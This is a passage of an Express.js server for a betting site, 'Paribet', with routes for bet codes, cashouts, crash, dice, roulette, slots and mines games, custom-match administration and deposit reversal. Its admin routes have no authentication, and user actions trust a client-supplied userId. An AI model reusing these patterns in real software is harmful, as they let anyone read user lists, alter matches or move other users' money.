  }
  const odds = fresh.kept.reduce((n, s) => n * Number(s.odd || 1), 1) || 0;
  res.json({
    ok: true,
    selections: fresh.kept,
    removed: fresh.removed,
    odds: Number(odds.toFixed(2)),
    notice: fresh.removed ? "Some matches in this code have already started or ended and were removed from your slip." : ""
  });
});

app.get("/api/bet/code/:code", async (req, res) => {
  const found = await findByCode(req.params.code);
  if (!found) return res.status(404).json({ ok: false, error: "Bet code not found" });
  const fresh = await refreshSelections(found.rec.selections || []);
  if (fresh.expired) {
    return res.status(410).json({ ok: false, error: "This booking code has expired because all included matches have already started or finished." });
  }
  res.json(slipPayload(found.rec, {
    placed: found.kind !== "book",
    booking: found.kind === "book",
    selections: fresh.kept,
    removed: fresh.removed,
    notice: fresh.removed ? "Some matches in this code have already started or ended and were removed from your slip." : "",
    odds: Number((fresh.kept.reduce((n, s) => n * Number(s.odd || 1), 1) || 0).toFixed(2))
  }));
});

app.post("/api/bet/load", async (req, res) => {
  const found = await findByCode(req.body.code);
  if (!found) return res.status(404).json({ ok: false, error: "Bet code not found" });
  const fresh = await refreshSelections(found.rec.selections || []);
  if (fresh.expired) {
    return res.status(410).json({ ok: false, error: "This booking code has expired because all included matches have already started or finished." });
  }
  const notice = fresh.removed
    ? "Some matches in this code have already started or ended and were removed from your slip."
    : "";
  res.json(slipPayload(found.rec, {
    placed: false,
    booking: found.kind === "book",
    selections: fresh.kept,
    removed: fresh.removed,
    notice,
    odds: Number((fresh.kept.reduce((n, s) => n * Number(s.odd || 1), 1) || 0).toFixed(2))
  }));
});

app.post("/api/bet/place-code", async (req, res) => {
  const user = await findUser({ id: String(req.body.userId || "") });
  const found = await findByCode(req.body.code);
  if (!user) return res.status(404).json({ ok: false, error: "Log in first" });
  if (isBannedPhone(user.phone)) return res.status(403).json({ ok: false, error: "This account is blocked" });
  if (!found) return res.status(404).json({ ok: false, error: "Bet code not found" });
  const fresh = await refreshSelections(found.rec.selections || []);
  if (fresh.expired) {
    return res.status(410).json({ ok: false, error: "This booking code has expired because all included matches have already started or finished." });
  }
  if (fresh.removed) {
    return res.status(400).json({ ok: false, error: "Some matches in this code have already started or ended and were removed from your slip." });
  }
  const selections = fresh.kept;
  const stake = money(req.body.stake);
  if (!selections.length) return res.status(400).json({ ok: false, error: "This code has no picks" });
  if (!isVirtualPhone(user.phone) && !(await hasDeposited(user.id))) {
    return res.status(403).json({ ok: false, error: "Deposit first, then you can load a bet code" });
  }
  if (stake < MIN_PLACE_STAKE) {
    return res.status(400).json({ ok: false, error: "Minimum stake amount to place a bet is 60,000 TZS." });
  }
  const already = recentPlace(user.id, selections, stake);
  if (already) {
    const latest = await findUser({ id: user.id });
    return res.json({ ok: true, bet: already, code: already.code, user: await withDepositFlag(latest), duplicate: true });
  }
  const matches = await matchesForSettlement([{ selections }]);
  const closed = live.closedMatchError(selections, matches);
  if (closed) return res.status(400).json({ ok: false, error: closed });
  const odds = selections.reduce((n, s) => n * Number(s.odd || 0), 1);
  if (!Number.isFinite(odds) || odds <= 1) return res.status(400).json({ ok: false, error: "Invalid odds" });
  if (!(isVirtualPhone(user.phone) ? await debitVirtual(user, stake) : await debit(user, stake))) {
    return res.status(400).json({
      ok: false,
      error: isVirtualPhone(user.phone) ? "Insufficient virtual balance" : "Insufficient balance. Please deposit"
    });
  }
  const rec = {
    id: nid(),
    userId: user.id,
    kind: "sports",
    purse: isVirtualPhone(user.phone) ? "virtual" : "cash",
    selections,
    stake,
    odds: Number(odds.toFixed(2)),
    payout: Math.round(stake * odds),
    status: "Open",
    paidOut: false,
    legs: [],
    code: await makeBetCode(),
    detail: selections.map((s) => `${s.home} vs ${s.away} · ${s.pick}`).join(" / "),
    ...nowStamp()
  };
  await saveBet(rec);
  rememberPlace(user.id, selections, stake, rec);
  if (found.kind === "book") {
    found.rec.placedBetId = rec.id;
    await saveBooking(found.rec);
  }
  const [settled] = await applySettlements([rec], matches);
  const latest = await findUser({ id: user.id });
  res.json({ ok: true, bet: settled || rec, code: rec.code, user: await withDepositFlag(latest) });
});

app.post("/api/bet/cashout", async (req, res) => {
  const user = await findUser({ id: String(req.body.userId || "") });
  const betId = String(req.body.betId || "");
  if (!user) return res.status(404).json({ ok: false, error: "Log in first" });
  const rows = await listBets(user.id);
  const rec = rows.find((b) => b.id === betId);
  if (!rec || rec.kind !== "sports") return res.status(404).json({ ok: false, error: "Bet not found" });
  if (["Won", "Lost", "Void", "Cashout"].includes(rec.status) || rec.paidOut) {
    return res.status(400).json({ ok: false, error: "This bet is already settled" });
  }
  const matches = await matchesForSettlement([rec]);
  const amount = live.offerCashout(rec, matches);
  if (amount == null) return res.status(400).json({ ok: false, error: "Cashout is available once the match is live" });
  if (amount <= 0) return res.status(400).json({ ok: false, error: "Cashout is not available for this score" });
  if (betIsVirtual(rec)) await creditVirtual(user, amount);
  else await credit(user, amount);
  const updated = {
    ...rec,
    status: "Cashout",
    payout: amount,
    paidOut: true,
    detail: `Cashed out ${amount} TZS`,
    ...nowStamp()
  };
  await saveBet(updated);
  const latest = await findUser({ id: user.id });
  res.json({ ok: true, bet: live.decorateBet(updated, matches), cashout: amount, user: await withDepositFlag(latest) });
});

app.get("/api/bets", async (req, res) => {
  const userId = String(req.query.userId || "");
  if (!userId) return res.json({ ok: true, data: [] });
  const rows = await settleUserSports(userId);
  const latest = await findUser({ id: userId });
  res.json({ ok: true, data: rows, user: latest ? await withDepositFlag(latest) : null });
});

app.post("/api/bets/check", async (req, res) => {
  const userId = String(req.body.userId || req.query.userId || "");
  const rows = userId ? await settleUserSports(userId) : [];
  const latest = userId ? await findUser({ id: userId }) : null;
  res.json(catalogPayload({
    data: rows,
    user: latest ? await withDepositFlag(latest) : null
  }));
});

app.get("/api/game/aviator/state", (req, res) => {
  res.json(aviatorPublic(String(req.query.userId || "")));
});

app.post("/api/game/aviator/bet", async (req, res) => {
  const user = await findUser({ id: String(req.body.userId || "") });
  const stake = money(req.body.stake);
  const slot = Number(req.body.slot) === 2 ? 2 : 1;
  const auto = Number(req.body.auto || 0);
  if (!user) return res.status(404).json({ ok: false, error: "Log in first" });
  if (liveAviator.phase !== "wait") return res.status(400).json({ ok: false, error: "Wait for the next round" });
  if (stake < 500) return res.status(400).json({ ok: false, error: "Minimum stake is TZS 500" });
  if (liveAviator.players.some((p) => p.userId === user.id && p.slot === slot)) {
    return res.status(400).json({ ok: false, error: "Already in this round" });
  }
  if (!(await debit(user, stake))) return res.status(400).json({ ok: false, error: "Insufficient balance. Please deposit" });
  liveAviator.players.push({
    id: nid(),
    name: user.username || "You",
    userId: user.id,
    slot,
    stake,
    cashed: false,
    cashAt: 0,
    auto: auto >= 1.1 ? Number(auto.toFixed(2)) : 0,
    recorded: false
  });
  const latest = await findUser({ id: user.id });
  res.json({ ok: true, ...aviatorPublic(user.id), user: publicUser(latest) });
});

app.post("/api/game/aviator/cashout", async (req, res) => {
  const userId = String(req.body.userId || "");
  const slot = Number(req.body.slot) === 2 ? 2 : 1;
  if (liveAviator.phase !== "fly") return res.status(400).json({ ok: false, error: "Plane is not flying" });
  const p = liveAviator.players.find((x) => x.userId === userId && x.slot === slot);
  if (!p) return res.status(400).json({ ok: false, error: "No bet this round" });
  if (p.cashed) return res.status(400).json({ ok: false, error: "Already cashed out" });
  const at = aviatorMult(liveAviator);
  if (at >= liveAviator.crash) return res.status(400).json({ ok: false, error: "Too late" });
  const win = await cashAviatorPlayer(p, at);
  const latest = await findUser({ id: userId });
  res.json({ ok: true, win, at: p.cashAt, status: "Won", ...aviatorPublic(userId), user: latest ? publicUser(latest) : undefined });
});

app.post("/api/game/play", async (req, res) => {
  const user = await findUser({ id: String(req.body.userId || "") });
  const kind = String(req.body.kind || "");
  const stake = money(req.body.stake);
  if (!user) return res.status(404).json({ ok: false, error: "Log in first" });
  if (stake < 500) return res.status(400).json({ ok: false, error: "Minimum stake is TZS 500" });
  if (!(await debit(user, stake))) return res.status(400).json({ ok: false, error: "Insufficient balance. Please deposit" });

  let win = 0;
  let detail = "";
  let odd = 0;
  if (kind === "dice") {
    const pick = String(req.body.pick || "over");
    const roll = 1 + Math.floor(Math.random() * 100);
    const hit = pick === "over" ? roll >= 50 : roll < 50;
    odd = 1.92;
    if (hit) win = Math.round(stake * odd);
    detail = `Rolled ${roll} · ${pick}`;
  } else if (kind === "roulette") {
    const pick = String(req.body.pick || "red");
    const n = Math.floor(Math.random() * 37);
    const color = n === 0 ? "green" : n % 2 === 0 ? "black" : "red";
    odd = pick === "green" ? 14 : 1.95;
    if (pick === color) win = Math.round(stake * odd);
    detail = `Ball ${n} ${color} · bet ${pick}`;
  } else if (kind === "slots") {
    const symbols = ["7", "★", "P", "◆", "A"];
    const reels = [0, 0, 0].map(() => symbols[Math.floor(Math.random() * symbols.length)]);
    if (reels[0] === reels[1] && reels[1] === reels[2]) {
      odd = reels[0] === "7" ? 12 : 6;
      win = stake * odd;
    } else if (reels[0] === reels[1] || reels[1] === reels[2]) {
      odd = 1.5;
      win = Math.round(stake * odd);
    }
    detail = reels.join(" | ");
  } else if (kind === "mines") {
    const safe = Number(req.body.safe || 1);
    const mines = 3;
    const tiles = 25;
    const boom = Math.random() < mines / Math.max(2, tiles - safe);
    odd = Number((1.2 + safe * 0.35).toFixed(2));
    if (!boom) win = Math.round(stake * odd);
    detail = boom ? "Hit a mine" : `${safe} safe tiles`;
  } else {
    return res.status(400).json({ ok: false, error: "Unknown game" });
  }

  if (win) await credit(user, win);
  const rec = {
    id: nid(),
    userId: user.id,
    kind,
    selections: [{ pick: kind, odd, home: kind, away: detail }],
    stake,
    odds: odd,
    payout: win,
    status: win ? "Won" : "Lost",
    detail,
    ...nowStamp()
  };
  await saveBet(rec);
  const latest = await findUser({ id: user.id });
  res.json({ ok: true, win, detail, status: rec.status, user: publicUser(latest) });
});

app.get("/api/admin/users", async (req, res) => {
  try {
    const rows = await listUsers(String(req.query.q || "").trim());
    res.json({ ok: true, total: rows.length, persist: mongoReady() ? "mongo" : "file", data: rows });
  } catch (err) {
    res.status(500).json({ ok: false, error: "Failed to load" });
  }
});

app.get("/admin", (_req, res) => {
  res.sendFile(path.join(__dirname, "public", "admin.html"));
});

app.get("/admin/matches", (_req, res) => {
  res.sendFile(path.join(__dirname, "public", "admin-matches.html"));
});

app.get("/api/admin/matches", async (_req, res) => {
  try {
    await refreshCustomCache();
    res.json({
      ok: true,
      persist: mongoReady() ? "mongo" : "file",
      data: customRows.map((row) => customMatches.applyCustom(row))
    });
  } catch (err) {
    res.status(500).json({ ok: false, error: "Failed to load matches" });
  }
});

app.post("/api/admin/matches", async (req, res) => {
  try {
    const home = String(req.body?.home || "").trim();
    const away = String(req.body?.away || "").trim();
    if (!home || !away) return res.status(400).json({ ok: false, error: "Home and away are required" });
    const rec = customMatches.normalizeCustom({
      ...req.body,
      id: "custom-" + nid()
    });
    await saveCustomMatch(rec);
    await refreshCustomCache();
    res.json({ ok: true, match: customMatches.applyCustom(rec) });
  } catch (err) {
    res.status(500).json({ ok: false, error: "Failed to create match" });
  }
});

app.patch("/api/admin/matches/:id", async (req, res) => {
  try {
    await refreshCustomCache();
    const existing = customRows.find((row) => row.id === req.params.id);
    if (!existing) return res.status(404).json({ ok: false, error: "Match not found" });
    const body = { ...req.body };
    const rec = customMatches.normalizeCustom(body, existing);
    rec.id = existing.id;
    await saveCustomMatch(rec);
    await refreshCustomCache();
    res.json({ ok: true, match: customMatches.applyCustom(rec) });
  } catch (err) {
    res.status(500).json({ ok: false, error: "Failed to update match" });
  }
});

app.delete("/api/admin/matches/:id", async (req, res) => {
  try {
    await deleteCustomMatch(String(req.params.id || ""));
    await refreshCustomCache();
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ ok: false, error: "Failed to delete match" });
  }
});

app.get("/app/paribet.apk", (_req, res) => {
  const apk = path.join(__dirname, "public", "app", "paribet.apk");
  if (!fs.existsSync(apk)) {
    return res.status(404).json({
      ok: false,
      error: "APK not ready yet. Use Install Paribet App on /download."
    });
  }
  res.setHeader("Content-Type", "application/vnd.android.package-archive");
  res.setHeader("Content-Disposition", 'attachment; filename="paribet.apk"');
  return res.sendFile(apk);
});

app.get(["/download", "/download.html", "/get-app"], (_req, res) => {
  res.sendFile(path.join(__dirname, "public", "download.html"));
});

app.get("/health", (_req, res) => {
  res.json({
    ok: true,
    app: "paribet",
    host: PUBLIC_HOST,
    origin: PUBLIC_ORIGIN,
    persist: mongoReady() ? "mongo" : "file",
    mongo: mongoReady(),
    download: "/download",
    apk: fs.existsSync(path.join(__dirname, "public", "app", "paribet.apk"))
  });
});

function sendIndex(req, res) {
  const file = path.join(__dirname, "public", "index.html");
  let html = fs.readFileSync(file, "utf8");
  const payload = JSON.stringify(homeCatalogPayload()).replace(/</g, "\\u003c");
  html = html.replace("</head>", `<script>window.PARIBET_HOME=${payload};</script></head>`);
  const body = Buffer.from(html);
  res.setHeader("Content-Type", "text/html; charset=utf-8");
  res.setHeader("Cache-Control", "no-store");
  if (String(req.headers["accept-encoding"] || "").includes("gzip")) {
    zlib.gzip(body, (err, gz) => {
      if (err) return res.end(body);
      res.setHeader("Content-Encoding", "gzip");
      res.end(gz);
    });
    return;
  }
  res.end(body);
}

app.get("*", (req, res, next) => {
  if (req.path.startsWith("/api")) return next();
  if (req.path.startsWith("/admin")) return next();
  sendIndex(req, res);
});

async function reverseFakeDeposits() {
  const rows = mongoReady()
    ? await Payment.find({ kind: "deposit", credited: true, verified: { $ne: true } }).lean()
    : readJson(PAY_FILE).filter((r) => r.kind === "deposit" && r.credited && !r.verified);
  let reversed = 0;
  for (const rec of rows) {
    if (rec.orderId) {
      const live = await fimipay.getOrder(rec.orderId);
      if (fimiUnreadable(live)) continue;
      if (fimipay.isPaid(live) && depositAmountMatches(rec, live)) {
        rec.verified = true;
        rec.status = "PAID";
        rec.credited = true;
        rec.message = "Deposit received";
        await savePayment(rec);
        continue;
      }
    }
    const user = await findUser({ id: rec.userId });
    if (user) {
      user.balance = Math.max(0, money(user.balance) - money(rec.amount));
      await saveUser(user);
    }
    rec.credited = false;
    rec.status = "REVERSED";
    rec.message = "Reversed unconfirmed deposit";
    await savePayment(rec);
    reversed += 1;
  }
  if (reversed) console.log("reversed unconfirmed deposits", reversed);
}

async function loadHarakaKey() {
  if (harakapay.configured()) return;
  if (!mongoReady()) return;
  const doc = await mongoose.connection.collection("paribet_settings").findOne({ id: "harakapay" });
  if (doc && doc.apiKey) harakapay.setKey(doc.apiKey);
}

async function start(opts = {}) {
  const listen = opts.listen !== false;
  if (MONGODB_URI && mongoose.connection.readyState !== 1) {
    await mongoose.connect(MONGODB_URI, {
      serverSelectionTimeoutMS: 8000,
      socketTimeoutMS: 20000,
      maxPoolSize: 10
    });
    console.log("MongoDB connected");
  } else if (!MONGODB_URI) {
    console.log("No MONGODB_URI; using local file store");
  }
  await reverseFakeDeposits();
  await grantVirtualAccounts().catch((err) => console.log("virtual grant", err.message));
  await loadHarakaKey().catch((err) => console.log("harakapay key", err.message));
  await seedCustomMatches().catch((err) => console.log("custom matches", err.message));
  try {
    await Promise.race([
      refreshFixtures(),
      new Promise((_, reject) => setTimeout(() => reject(new Error("fixture warmup timeout")), 25000))
    ]);
  } catch (err) {
    console.log("first fixture load", err.message);
    refreshFixtures().catch((e) => console.log("fixture retry", e.message));
  }
  setInterval(() => {
    refreshFixtures().catch((err) => console.log("fixture refresh", err.message));
  }, FIXTURE_REFRESH_MS);
  sweepOpenDeposits().catch((err) => console.log("deposit sweep", err.message));
  setInterval(() => {
    sweepOpenDeposits().catch((err) => console.log("deposit sweep", err.message));
  }, 20000);
  if (!listen) return;
  app.listen(PORT, () => {
    console.log(`Paribet http://localhost:${PORT}`);
  });
}

if (require.main === module) {
  start().catch((err) => {
    console.log("Startup error:", err);
    process.exit(1);
  });
} else {
  module.exports = { app, start };
}
